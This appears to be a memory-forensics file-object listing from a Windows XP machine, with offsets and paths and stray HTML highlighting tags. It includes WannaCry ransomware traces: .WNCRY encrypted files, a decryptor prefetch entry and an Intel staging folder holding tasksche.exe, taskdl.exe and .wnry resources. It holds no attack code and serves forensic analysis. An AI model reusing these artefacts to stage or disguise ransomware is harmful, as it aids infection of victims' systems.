0x2172198	\Endpoint	112
0x2175038	\<span class="token variable">$Directory</span>	112
0x2179038	\<span class="token variable">$Directory</span>	112
0x2179f90	\<span class="token variable">$Directory</span>	112
0x217a028	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x217cef8	\WINDOWS\system32\<span class="token variable">$winnt</span>$<span class="token punctuation">.</span>inf	112
0x217e028	\scerpc	112
0x217e138	\scerpc	112
0x217e378	\<span class="token variable">$Directory</span>	112
0x217ef90	\<span class="token variable">$Directory</span>	112
0x2180320	\<span class="token variable">$Directory</span>	112
0x2183038	\<span class="token variable">$Directory</span>	112
0x2184128	\WINDOWS\system32	112
0x2184318	\<span class="token variable">$Directory</span>	112
0x2185320	\<span class="token variable">$Directory</span>	112
0x2187f90	\WINDOWS\system32\olecnv32<span class="token punctuation">.</span>dll	112
0x21885d8	\WINDOWS\system32\ndptsp<span class="token punctuation">.</span>tsp	112
0x2189238	\WINDOWS\Tasks	112
0x218b028	\WINDOWS\system32\dllcache	112
0x218b690	\net\NtControlPipe6	112
0x218b848	\WINDOWS\system32\drivers\etc	112
0x218b8e0	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Address Book<span class="token punctuation">.</span>lnk	112
0x218c320	\epmapper	112
0x218ce08	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x218cf90	\<span class="token variable">$Directory</span>	112
0x218de68	\net\NtControlPipe3	112
0x218e0c8	\Endpoint	112
0x218ff10	\<span class="token variable">$Directory</span>	112
0x2190038	\<span class="token variable">$Directory</span>	112
0x2191038	\<span class="token variable">$Directory</span>	112
0x2192d78	\<span class="token variable">$Directory</span>	112
0x2194840	\<span class="token variable">$Directory</span>	112
0x21948d8	\WINDOWS\system32\olecli32<span class="token punctuation">.</span>dll	112
0x2194d00	\<span class="token variable">$Directory</span>	112
0x2195038	\<span class="token variable">$Directory</span>	112
0x2199418	\WINDOWS\system32\unimdm<span class="token punctuation">.</span>tsp	112
0x219a130	\ntsvcs	112
0x219be98	\TerminalServer\AutoReconnect	112
0x219c198	\wkssvc	112
0x219cee8	\<span class="token variable">$Directory</span>	112
0x219d028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Minesweeper<span class="token punctuation">.</span>lnk	112
0x219d1c0	\Documents and Settings\LocalService\Cookies\index<span class="token punctuation">.</span>dat	112
0x219d908	\Documents and Settings\All Users\Application <span class="token keyword">Data</span>\Microsoft\User Account Pictures\Default Pictures\chess<span class="token punctuation">.</span>bmp<span class="token punctuation">.</span>WNCRY	112
0x219e120	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x219e320	\<span class="token variable">$Directory</span>	112
0x219f320	\WINDOWS\system32\hnetwiz<span class="token punctuation">.</span>dll	112
0x219f750	\WINDOWS\system32\ipnathlp<span class="token punctuation">.</span>dll	112
0x219fb70	\Endpoint	112
0x219fdf0	\<span class="token variable">$Directory</span>	112
0x21a0028	\ROUTER	112
0x21a0848	\net\NtControlPipe11	112
0x21a2320	\<span class="token variable">$Directory</span>	112
0x21a45a8	\<span class="token variable">$Directory</span>	112
0x21a5668	\<span class="token variable">$Directory</span>	112
0x21a6c68	\pagefile<span class="token punctuation">.</span>sys	112
0x21a6d00	\WINDOWS\system32\wow32<span class="token punctuation">.</span>dll	112
0x21a7500	\<span class="token variable">$Directory</span>	112
0x21a75a8	\<span class="token variable">$Directory</span>	112
0x21a7f10	\Documents and Settings\NetworkService\NTUSER<span class="token punctuation">.</span>DAT	112
0x21a88d8	\Documents and Settings\NetworkService\ntuser<span class="token punctuation">.</span>dat<span class="token punctuation">.</span>LOG	112
0x21a8f90	\winlogonrpc	112
0x21a98f0	\atsvc	112
0x21aaef8	\WINDOWS\system32\config\Internet<span class="token punctuation">.</span>evt	112
0x21aaf90	\Program Files\Common Files\Microsoft Shared\web server extensions\40\isapi\_vti_adm	112
0x21ac5e0	\WINDOWS\system32\mui\0411	112
0x21adf90	\WINDOWS\repair\setup<span class="token punctuation">.</span>log	112
0x21ae220	\net\NtControlPipe2	112
0x21aff90	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\desktop<span class="token punctuation">.</span>ini	112
0x21b0320	\net\NtControlPipe4	112
0x21b0f90	\WINDOWS\Prefetch\@WANADECRYPTOR@<span class="token punctuation">.</span>EXE-06F053F5<span class="token punctuation">.</span>pf	112
0x21b1e68	\WINDOWS\system32\mui\041a	112
0x21b1f90	\WINDOWS\system32\mui\0418	112
0x21b2028	\WINDOWS\system32\mui\0406	112
0x21b2108	\WINDOWS\system32\mui\0407	112
0x21b2c48	\WINDOWS\system32\rasppp<span class="token punctuation">.</span>dll	112
0x21b3e90	\WINDOWS\system32\mui\0425	112
0x21b3f90	\WINDOWS\system32\mui\041e	112
0x21b6028	\Program Files\xerox\nwwia	112
0x21b6438	\WINDOWS\system32\mui\0816	112
0x21b6560	\WINDOWS\system32\mui\0804	112
0x21b72c0	\net\NtControlPipe2	112
0x21b7e40	\WINDOWS\system32\mui\0402	112
0x21b7f68	\WINDOWS\system32\mui\0C0A	112
0x21b8028	\Endpoint	112
0x21b8ec0	\net\NtControlPipe0	112
0x21b9028	\Documents and Settings\LocalService\ntuser<span class="token punctuation">.</span>dat<span class="token punctuation">.</span>LOG	112
0x21b9318	\WINDOWS\system32\IME\CINTLGNT	112
0x21b9748	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21ba868	\WINDOWS\system32\davclnt<span class="token punctuation">.</span>dll	112
0x21bb028	\Documents and Settings\LocalService\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat<span class="token punctuation">.</span>LOG	112
0x21bc068	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21be198	\255	112
0x21bf230	\WINDOWS\system32\Setup	112
0x21bf318	\WINDOWS\system32\Com	112
0x21bf758	\Ctx_WinStation_API_service	112
0x21bfc08	\WINDOWS\ime\imkr6_1\applets	112
0x21c0dd0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21c1198	\WINDOWS\system32	112
0x21c1318	\Program Files\Internet Explorer\Connection Wizard	112
0x21c13f0	\WINDOWS\system32\xircom	112
0x21c1688	\WINDOWS\ime\imkr6_1	112
0x21c1720	\Program Files\Common Files\Microsoft Shared\MSInfo	112
0x21c1a98	\Program Files\Common Files\SpeechEngines\Microsoft\Lexicon\1033	112
0x21c1bc0	\WINDOWS\system32\IME\PINTLGNT	112
0x21c1c80	\WINDOWS\ime\shared	112
0x21c21f0	\Program Files\Common Files\System	112
0x21c2288	\Program Files\Windows NT	112
0x21c2830	\WINDOWS\srchasst	112
0x21c28c8	\WINDOWS\ime	112
0x21c2960	\Program Files\Movie Maker	112
0x21c29f8	\WINDOWS\Resources\Themes\Luna	112
0x21c2ad0	\Documents and Settings\NetworkService\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat<span class="token punctuation">.</span>LOG	112
0x21c2ef8	\Program Files\Windows Media Player	112
0x21c2f90	\Program Files\Common Files\Microsoft Shared\DAO	112
0x21c3238	\WINDOWS\system32\wbem\wmiprvse<span class="token punctuation">.</span>exe	112
0x21c3610	\WINDOWS\pchealth\UploadLB\Binaries	112
0x21c3c58	\<span class="token variable">$Directory</span>	112
0x21c3d00	\<span class="token variable">$Directory</span>	112
0x21c3ea8	\WINDOWS\system32\mui\0427	112
0x21c3f90	\WINDOWS\system32\mui\0426	112
0x21c4c58	\<span class="token variable">$Directory</span>	112
0x21c4d00	\<span class="token variable">$Directory</span>	112
0x21c59a0	\WINDOWS	112
0x21c5f90	\WINDOWS\system32\wbem\xml	112
0x21c6028	\WINDOWS\system32\mui\0405	112
0x21c61c8	\Program Files\Common Files\Microsoft Shared\Triedit	112
0x21c62f0	\WINDOWS\ime\imjp8_1	112
0x21c6f90	\WINDOWS\system32\upnp<span class="token punctuation">.</span>dll	112
0x21c7108	\WINDOWS\system32\mui\0404	112
0x21c72f0	\winlogonrpc	112
0x21c8320	\winlogonrpc	112
0x21c8c68	\Documents and Settings\donny	112
0x21c9c68	\WINDOWS\system32\filemgmt<span class="token punctuation">.</span>dll	112
0x21ca028	\Endpoint	112
0x21cb198	\WINDOWS\system32	112
0x21cc870	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Tour Windows XP<span class="token punctuation">.</span>lnk	112
0x21cd108	\WINDOWS\system32\mui\0408	112
0x21cd438	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Command Prompt<span class="token punctuation">.</span>lnk	112
0x21cd508	\Program Files\Outlook Express\msimn<span class="token punctuation">.</span>exe	112
0x21cdbc8	\Program Files\Common Files\Microsoft Shared\web server extensions\40\isapi	112
0x21cdc60	\Program Files\Common Files\Microsoft Shared\web server extensions\40\bin\1033	112
0x21cde18	\WINDOWS\system32\mui\040b	112
0x21ce1d0	\WINDOWS\system32\mui\0410	112
0x21ce2f8	\WINDOWS\system32\mui\040e	112
0x21ce898	\Program Files\Common Files\Microsoft Shared\web server extensions\40\_vti_bin	112
0x21ceba0	\Program Files\MSN Gaming Zone\Windows\bckgzm<span class="token punctuation">.</span>exe	112
0x21cf260	\WINDOWS\system32\usmt	112
0x21cf3f0	\WINDOWS\system32\mui\0401	112
0x21cf4b0	\Program Files\Windows NT\Accessories	112
0x21cfb68	\WINDOWS\Debug\PASSWD<span class="token punctuation">.</span>LOG	112
0x21d08d8	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21d0d00	\Program Files\microsoft frontpage\version3<span class="token punctuation">.</span>0\bin	112
0x21d0dd0	\WINDOWS\system32\wbem\mof	112
0x21d1028	\Endpoint	112
0x21d15a8	\Program Files\Common Files\Microsoft Shared\web server extensions\40\bots\vinavbar	112
0x21d1d60	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21d2138	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21d2238	\Program Files\Common Files\Microsoft Shared\web server extensions\40\admisapi\scripts	112
0x21d26a8	\Program Files\Common Files\Microsoft Shared\web server extensions\40\servsupp	112
0x21d2740	\WINDOWS\system32\drivers	112
0x21d2f50	\WINDOWS\Fonts	112
0x21d3378	\Program Files\Common Files\Microsoft Shared\web server extensions\40\bin	112
0x21d3410	\WINDOWS\system32\inetsrv	112
0x21d3850	\Ctx_WinStation_API_service	112
0x21d3c60	\Program Files\Common Files\Microsoft Shared\web server extensions\40\_vti_bin\_vti_aut	112
0x21d4028	\Endpoint	112
0x21d4550	\WINDOWS\SoftwareDistribution\DataStore\Logs\edb<span class="token punctuation">.</span>log	112
0x21d5028	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21d5198	\WINDOWS\system32\netui1<span class="token punctuation">.</span>dll	112
0x21d6218	\Program Files\Common Files\Microsoft Shared\web server extensions\40\admcgi\scripts	112
0x21d6318	\WINDOWS\system32\1033	112
0x21d69d8	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>SystemCompatible_6595b64144ccf1df_5<span class="token punctuation">.</span>1<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>2000_x-ww_bcc9a281<span class="token punctuation">.</span>Manifest	112
0x21d7908	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Networking<span class="token punctuation">.</span>RtcRes_6595b64144ccf1df_5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>2<span class="token punctuation">.</span>3_en_16a24bc0<span class="token punctuation">.</span>Manifest	112
0x21d79a0	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Networking<span class="token punctuation">.</span>RtcDll_6595b64144ccf1df_5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>2<span class="token punctuation">.</span>3_x-ww_d6bd8b95<span class="token punctuation">.</span>Manifest	112
0x21d7e08	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Microsoft Update Catalog<span class="token punctuation">.</span>lnk	112
0x21d7f90	\WINDOWS\system32\es<span class="token punctuation">.</span>dll	112
0x21d8690	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21d8ac0	\Intel\ivecuqmanpnirkt615\s<span class="token punctuation">.</span>wnry	112
0x21da708	\WINDOWS\system32\OEMINFO<span class="token punctuation">.</span>INI	112
0x21dac68	\WINDOWS\Installer\<span class="token punctuation">{</span>20C31435-2A0A-4580-BE8B-AC06FC243CA4<span class="token punctuation">}</span>\python_icon<span class="token punctuation">.</span>exe	112
0x21dad60	\WINDOWS\Help	112
0x21dadf8	\Program Files\Common Files\Microsoft Shared\web server extensions\40\_vti_bin\_vti_adm	112
0x21db7b0	\WINDOWS\system32	112
0x21dc028	\Intel\ivecuqmanpnirkt615\taskdl<span class="token punctuation">.</span>exe	112
0x21dc3a8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Character Map<span class="token punctuation">.</span>lnk	112
0x21dc440	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Notepad<span class="token punctuation">.</span>lnk	112
0x21dc578	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Local Security Policy<span class="token punctuation">.</span>lnk	112
0x21dc940	\WINDOWS\system32\rcimlby<span class="token punctuation">.</span>exe	112
0x21dc9d8	\WINDOWS\explorer<span class="token punctuation">.</span>exe	112
0x21dcb68	\Endpoint	112
0x21dce00	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Program Compatibility Wizard<span class="token punctuation">.</span>lnk	112
0x21dcf90	\Documents and Settings\NetworkService\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat	112
0x21dd238	\WINDOWS\system32\davclnt<span class="token punctuation">.</span>dll	112
0x21dd440	\WINDOWS\system32\mfc42<span class="token punctuation">.</span>dll	112
0x21dd4d8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\desktop<span class="token punctuation">.</span>ini	112
0x21dd6a8	\protected_storage	112
0x21ddb80	\WINDOWS\system32\wucltui<span class="token punctuation">.</span>dll<span class="token punctuation">.</span>mui	112
0x21ddf90	\WINDOWS\system32\taskkill<span class="token punctuation">.</span>exe	112
0x21de828	\WINDOWS\Fonts\arialbd<span class="token punctuation">.</span>ttf	112
0x21df420	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Remote Assistance<span class="token punctuation">.</span>lnk	112
0x21e0988	\WINDOWS\system32\attrib<span class="token punctuation">.</span>exe	112
0x21e0c20	\<span class="token variable">$Directory</span>	112
0x21e0d98	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\Accessibility Wizard<span class="token punctuation">.</span>lnk	112
0x21e16b0	\Endpoint	112
0x21e1748	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Python 2<span class="token punctuation">.</span>7\Python Manuals<span class="token punctuation">.</span>lnk	112
0x21e2760	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Internet Checkers<span class="token punctuation">.</span>lnk	112
0x21e28f8	\WINDOWS\system32\fldrclnr<span class="token punctuation">.</span>dll	112
0x21e2ad8	\WINDOWS\system32\wbem\Repository\FS\INDEX<span class="token punctuation">.</span>BTR	112
0x21e2b70	\WINDOWS\system32\wbem\Repository\FS\OBJECTS<span class="token punctuation">.</span>MAP	112
0x21e5098	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21e5418	\WINDOWS\system32\rundll32<span class="token punctuation">.</span>exe	112
0x21e55c0	\Winsock2\CatalogChangeListener-400-0	112
0x21e5be8	\WINDOWS\system32\oembios<span class="token punctuation">.</span>bin	112
0x21e5d20	\<span class="token variable">$Extend</span>\<span class="token variable">$ObjId</span>	112
0x21e7038	\<span class="token variable">$Directory</span>	112
0x21e72e0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21e7418	\Endpoint	112
0x21e75a8	\Documents and Settings\LocalService\Local Settings\desktop<span class="token punctuation">.</span>ini	112
0x21e7c68	\spoolss	112
0x21e7df8	\WINDOWS\system32\config\SysEvent<span class="token punctuation">.</span>Evt	112
0x21e8740	\WINDOWS\system32\config\SecEvent<span class="token punctuation">.</span>Evt	112
0x21e88b0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\System Information<span class="token punctuation">.</span>lnk	112
0x21e8980	\Program Files\MSN Gaming Zone\Windows\hrtzzm<span class="token punctuation">.</span>exe	112
0x21e8b38	\WINDOWS\WinSxS	112
0x21e8f28	\Program Files\Common Files\System\msadc	112
0x21e9c28	\Endpoint	112
0x21eaf90	\WINDOWS\system32\els<span class="token punctuation">.</span>dll	112
0x21eb250	\WINDOWS\WinSxS\Policies\x86_policy<span class="token punctuation">.</span>5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Networking<span class="token punctuation">.</span>Rtcdll_6595b64144ccf1df_x-ww_c7b7206f\5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>2<span class="token punctuation">.</span>3<span class="token punctuation">.</span>Policy	112
0x21eb2e8	\WINDOWS\WinSxS\Policies\x86_policy<span class="token punctuation">.</span>5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Networking<span class="token punctuation">.</span>Dxmrtp_6595b64144ccf1df_x-ww_362e60dd\5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>2<span class="token punctuation">.</span>3<span class="token punctuation">.</span>Policy	112
0x21eb420	\Program Files\Common Files\Microsoft Shared\MSInfo\msinfo32<span class="token punctuation">.</span>exe	112
0x21ec748	\wkssvc	112
0x21ec970	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21ed748	\wkssvc	112
0x21ed810	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Networking<span class="token punctuation">.</span>Dxmrtp_6595b64144ccf1df_5<span class="token punctuation">.</span>2<span class="token punctuation">.</span>2<span class="token punctuation">.</span>3_x-ww_468466a7<span class="token punctuation">.</span>Manifest	112
0x21ed9e0	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>GdiPlus_6595b64144ccf1df_1<span class="token punctuation">.</span>0<span class="token punctuation">.</span>6002<span class="token punctuation">.</span>23084_x-ww_f3f35550<span class="token punctuation">.</span>Manifest	112
0x21ee698	\WINDOWS\system32\freecell<span class="token punctuation">.</span>exe	112
0x21eeaf0	\WINDOWS\system32\drprov<span class="token punctuation">.</span>dll	112
0x21eef90	\ntsvcs	112
0x21ef980	\WINDOWS\system32\netshell<span class="token punctuation">.</span>dll	112
0x21efc80	\protected_storage	112
0x21f02b8	\<span class="token variable">$Directory</span>	112
0x21f0b70	\<span class="token variable">$Directory</span>	112
0x21f1418	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Files and Settings Transfer Wizard<span class="token punctuation">.</span>lnk	112
0x21f1700	\Program Files\Common Files\Microsoft Shared\web server extensions\40\isapi\_vti_aut	112
0x21f18d8	\WINDOWS\system32\msiexec<span class="token punctuation">.</span>exe	112
0x21f1c88	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Outlook Express<span class="token punctuation">.</span>lnk	112
0x21f1f90	\WINDOWS\SoftwareDistribution\DataStore\DataStore<span class="token punctuation">.</span>edb	112
0x21f2368	\Documents and Settings\LocalService\Local Settings\Temporary Internet Files\Content<span class="token punctuation">.</span>IE5\index<span class="token punctuation">.</span>dat	112
0x21f2400	\Documents and Settings\donny\My Documents\desktop<span class="token punctuation">.</span>ini	112
0x21f2910	\<span class="token variable">$Directory</span>	112
0x21f2b70	\<span class="token variable">$Directory</span>	112
0x21f3870	\Intel\ivecuqmanpnirkt615\tasksche<span class="token punctuation">.</span>exe	112
0x21f3d00	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x21f3d98	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Entertainment\Windows Media Player<span class="token punctuation">.</span>lnk	112
0x21f4f90	\Documents and Settings\donny\<span class="token function">Start</span> Menu	112
0x220ea70	\System Volume Information\tracking<span class="token punctuation">.</span>log	112
0x220ec40	\Intel\ivecuqmanpnirkt615\msg\m_turkish<span class="token punctuation">.</span>wnry	112
0x220feb8	\WINDOWS\system32\MSCTF<span class="token punctuation">.</span>dll	112
0x2210278	\WINDOWS\system32\config\software<span class="token punctuation">.</span>LOG	112
0x22109d0	\WINDOWS\AppPatch	112
0x2210df0	\<span class="token variable">$Directory</span>	112
0x2211028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\Network Connections<span class="token punctuation">.</span>lnk	112
0x22118f8	\WINDOWS\system32\msnsspc<span class="token punctuation">.</span>dll	112
0x2211d20	\WINDOWS\system32\winipsec<span class="token punctuation">.</span>dll	112
0x2211f90	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\System Restore<span class="token punctuation">.</span>lnk	112
0x2212028	\Intel\ivecuqmanpnirkt615\msg\m_russian<span class="token punctuation">.</span>wnry	112
0x2212668	\WINDOWS\system32\oakley<span class="token punctuation">.</span>dll	112
0x2212a90	\WINDOWS\system32\ipsecsvc<span class="token punctuation">.</span>dll	112
0x2212eb8	\WINDOWS\system32\srvsvc<span class="token punctuation">.</span>dll	112
0x22133b8	\WINDOWS\system32\dhcpcsvc<span class="token punctuation">.</span>dll	112
0x2213c28	\WINDOWS\system32\digest<span class="token punctuation">.</span>dll	112
0x22148f8	\WINDOWS\system32\credssp<span class="token punctuation">.</span>dll	112
0x22159a0	\WINDOWS\WinSxS\Policies\x86_policy<span class="token punctuation">.</span>1<span class="token punctuation">.</span>0<span class="token punctuation">.</span>Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>GdiPlus_6595b64144ccf1df_x-ww_4e8510ac\1<span class="token punctuation">.</span>0<span class="token punctuation">.</span>6002<span class="token punctuation">.</span>23084<span class="token punctuation">.</span>Policy	112
0x2215c28	\WINDOWS\system32\netlogon<span class="token punctuation">.</span>dll	112
0x2216028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\desktop<span class="token punctuation">.</span>ini	112
0x2216510	\WINDOWS\system32\pstorsvc<span class="token punctuation">.</span>dll	112
0x22168f8	\WINDOWS\system32\wdigest<span class="token punctuation">.</span>dll	112
0x2216f28	\WINDOWS\system32\msxml3r<span class="token punctuation">.</span>dll	112
0x2217200	\WINDOWS\system32\wbem	112
0x2217528	\Intel\ivecuqmanpnirkt615\msg\m_spanish<span class="token punctuation">.</span>wnry	112
0x2217668	\WINDOWS\system32\netmsg<span class="token punctuation">.</span>dll	112
0x2217a90	\WINDOWS\system32\iphlpapi<span class="token punctuation">.</span>dll	112
0x2217cd0	\WINDOWS\system32\rasmans<span class="token punctuation">.</span>dll	112
0x2217f90	\WINDOWS\pchealth\helpctr\binaries\pchsvc<span class="token punctuation">.</span>dll	112
0x2218320	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Entertainment\Volume Control<span class="token punctuation">.</span>lnk	112
0x22184b0	\WINDOWS\system32\netman<span class="token punctuation">.</span>dll	112
0x2218800	\WINDOWS\system32\winspool<span class="token punctuation">.</span>drv	112
0x2218c28	\WINDOWS\system32\schannel<span class="token punctuation">.</span>dll	112
0x22193f0	\<span class="token variable">$Directory</span>	112
0x22195a8	\WINDOWS\system32\dmserver<span class="token punctuation">.</span>dll	112
0x22199d0	\WINDOWS\system32\certcli<span class="token punctuation">.</span>dll	112
0x2219b30	\Intel\ivecuqmanpnirkt615\msg\m_slovak<span class="token punctuation">.</span>wnry	112
0x2219df8	\WINDOWS\system32\themeui<span class="token punctuation">.</span>dll	112
0x221aa90	\WINDOWS\system32\msapsspc<span class="token punctuation">.</span>dll	112
0x221aeb8	\WINDOWS\system32\lmhsvc<span class="token punctuation">.</span>dll	112
0x221b3d8	\WINDOWS\system32\uxtheme<span class="token punctuation">.</span>dll	112
0x221b800	\WINDOWS\system32\msacm32<span class="token punctuation">.</span>dll	112
0x221bc28	\WINDOWS\system32\winmm<span class="token punctuation">.</span>dll	112
0x221ceb8	\WINDOWS\system32\msvcrt40<span class="token punctuation">.</span>dll	112
0x221d3d8	\WINDOWS\system32\w32time<span class="token punctuation">.</span>dll	112
0x221dad8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Freecell<span class="token punctuation">.</span>lnk	112
0x221dd00	\WINDOWS\system32\es<span class="token punctuation">.</span>dll	112
0x221e4b0	\WINDOWS\system32\scesrv<span class="token punctuation">.</span>dll	112
0x221ed20	\WINDOWS\system32\kerberos<span class="token punctuation">.</span>dll	112
0x221f668	\WINDOWS\AppPatch\AcGenral<span class="token punctuation">.</span>dll	112
0x221fb90	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Internet Hearts<span class="token punctuation">.</span>lnk	112
0x221fd20	\WINDOWS\system32\dnsrslvr<span class="token punctuation">.</span>dll	112
0x2220668	\WINDOWS\system32\shgina<span class="token punctuation">.</span>dll	112
0x2220a90	\WINDOWS\system32\comres<span class="token punctuation">.</span>dll	112
0x2220e98	\WINDOWS\system32\umpnpmgr<span class="token punctuation">.</span>dll	112
0x22213d8	\WINDOWS\system32\cryptdll<span class="token punctuation">.</span>dll	112
0x2221800	\WINDOWS\system32\samsrv<span class="token punctuation">.</span>dll	112
0x2221c28	\WINDOWS\system32\samlib<span class="token punctuation">.</span>dll	112
0x2222028	\WINDOWS\ime\imkr6_1\dicts	112
0x22239d0	\WINDOWS\system32\rasapi32<span class="token punctuation">.</span>dll	112
0x2223df8	\WINDOWS\system32\adsldpc<span class="token punctuation">.</span>dll	112
0x22243b8	\WINDOWS\system32\activeds<span class="token punctuation">.</span>dll	112
0x2225128	\WINDOWS\system32\crypt32<span class="token punctuation">.</span>dll	112
0x22259d0	\WINDOWS\system32\mprapi<span class="token punctuation">.</span>dll	112
0x2225df8	\WINDOWS\system32\cryptui<span class="token punctuation">.</span>dll	112
0x2226740	\WINDOWS\system32\rastls<span class="token punctuation">.</span>dll	112
0x2226ab0	\WINDOWS\system32\drivers\fips<span class="token punctuation">.</span>sys	112
0x2226eb8	\WINDOWS\system32\userinit<span class="token punctuation">.</span>exe	112
0x2227128	\WINDOWS\system32\msasn1<span class="token punctuation">.</span>dll	112
